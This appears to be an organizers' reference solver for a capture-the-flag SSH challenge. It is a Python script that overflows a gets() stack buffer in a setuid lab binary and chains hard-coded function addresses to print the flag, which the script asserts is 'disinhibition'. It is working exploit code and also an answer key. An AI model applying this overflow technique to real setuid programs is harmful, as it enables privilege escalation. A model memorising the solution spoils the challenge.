#!/usr/bin/env python3
"""
Reference solver for the "When Boundaries Break" SSH challenge container —
for the organizing team's own verification, NOT shipped to players.

Usage: python3 solve.py <host> <port>
(connects over SSH as `player`; you'll be prompted for the password shown
in that team's SSH access panel)

How it works: /challenge/main has a 16-byte stack buffer read with gets()
(no stack protector, no PIE), so the saved return address sits 24 bytes in.
Overwriting it with a chain of the story-word functions' addresses (each one
`ret`s into the next since none take arguments) makes the setuid binary
print one flag letter per function, spelling the flag end to end.
"""
import struct
import subprocess
import sys

ADDRS = {
    "boundaries": 0x401236,
    "lines": 0x4012D4,
    "traces": 0x401388,
    "fractures": 0x40143C,
    "memories": 0x4014F0,
    "waiting": 0x4015A4,
    "touch": 0x401658,
    "belong": 0x40170C,
    "hidden": 0x4017C0,
    "things": 0x401874,
    "feel": 0x401928,
    "stay": 0x4019DC,
    "tell": 0x401A90,
}
ORDER = [
    "boundaries", "lines", "traces", "fractures", "memories", "waiting",
    "touch", "belong", "hidden", "things", "feel", "stay", "tell",
]
# Addresses above are from `nm main` against the image built by this repo's
# Dockerfile. If you rebuild with a different toolchain/base image, re-run
# `nm /challenge/main | grep -E " T (boundaries|lines|...)$"` over SSH first
# and update this dict — they're static because the binary is built -no-pie.

OFFSET = 24  # buffer[16] + saved rbp, empirically confirmed against this build


def build_payload() -> bytes:
    payload = b"A" * OFFSET
    payload += b"".join(struct.pack("<Q", ADDRS[name]) for name in ORDER)
    return payload + b"\n"


def main():
    if len(sys.argv) != 3:
        print(f"usage: {sys.argv[0]} <host> <port>")
        sys.exit(1)
    host, port = sys.argv[1], sys.argv[2]

    proc = subprocess.run(
        [
            "ssh", "-o", "StrictHostKeyChecking=no",
            "-o", "UserKnownHostsFile=/dev/null",
            "-p", port, f"player@{host}",
            "cd /challenge && ./main",
        ],
        input=build_payload(),
        capture_output=True,
    )
    letters = [
        line.split(b": ")[1].decode()
        for line in proc.stdout.splitlines()
        if line.startswith(b"Letter: ")
    ]
    flag = "".join(letters)
    print("flag letters seen:", flag)
    assert flag == "disinhibition", f"unexpected flag output: {flag!r}"
    print("OK — matches the seeded flag.")


if __name__ == "__main__":
    main()
